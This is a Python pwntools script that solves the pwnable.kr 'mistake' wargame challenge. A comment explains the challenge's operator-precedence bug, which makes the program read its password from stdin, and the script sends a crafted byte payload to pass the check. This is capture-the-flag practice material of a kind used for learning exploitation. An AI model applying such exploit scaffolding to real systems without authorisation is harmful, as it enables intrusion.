import argparse
import sys, os
sys.path.append(os.environ.get('PWNFAST_PATH'))
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
_p.add_argument('-s', action="store_true")
args = _p.parse_args()

PROG = './mistake'
host, port = 'pwnable.kr', 2222

def start():
    if args.r:
        return PwnRemote(PROG, host, port)
    elif args.s:
        return PwnSsh(PROG, 'mistake', host, port, 'guest')
    else:
        return PwnLocal(PROG, args.d)


### ------------------ EXPLOIT ------------------ ###

r = start()

# Condition in defining fd is off, it's evaluating fd = open(...) < 0
# Hence, fd=0 and the subsequent read is processing stdin
pay1 = b'\x01' * 10
pay2 = b'\x00' * 10

r.sl(pay1 + pay2)


r.interactive()
